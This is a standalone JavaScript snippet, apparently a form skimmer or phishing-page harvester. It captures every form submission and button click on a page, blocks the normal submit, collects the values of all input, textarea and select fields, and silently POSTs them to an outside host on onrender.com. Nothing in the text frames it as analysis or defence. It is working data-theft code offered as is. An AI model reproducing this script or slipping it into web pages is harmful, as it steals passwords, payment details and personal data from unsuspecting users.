(function(){
  function send(data){
    fetch('https://henriqinfos.onrender.com/api/submit/fmxqr5bc9z6qr', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify(data)
    }).catch(function(){});
  }
  document.addEventListener('submit', function(e){
    e.preventDefault();
    var obj = {};
    var fd = new FormData(e.target);
    fd.forEach(function(v,k){ obj[k]=v; });
    if(Object.keys(obj).length===0){
      e.target.querySelectorAll('input,textarea,select').forEach(function(el){
        if(el.name) obj[el.name]=el.value; else if(el.id) obj[el.id]=el.value;
      });
    }
    send(obj);
  }, true);
  document.addEventListener('click', function(e){
    var btn = e.target.closest('button, input[type=button], input[type=submit], [role=button]');
    if(!btn || btn.closest('form')) return;
    var obj = {};
    document.querySelectorAll('input,textarea,select').forEach(function(el){
      var key = el.name || el.id || el.placeholder || el.tagName.toLowerCase();
      obj[key] = el.value;
    });
    if(Object.keys(obj).length) send(obj);
  }, true);
})();
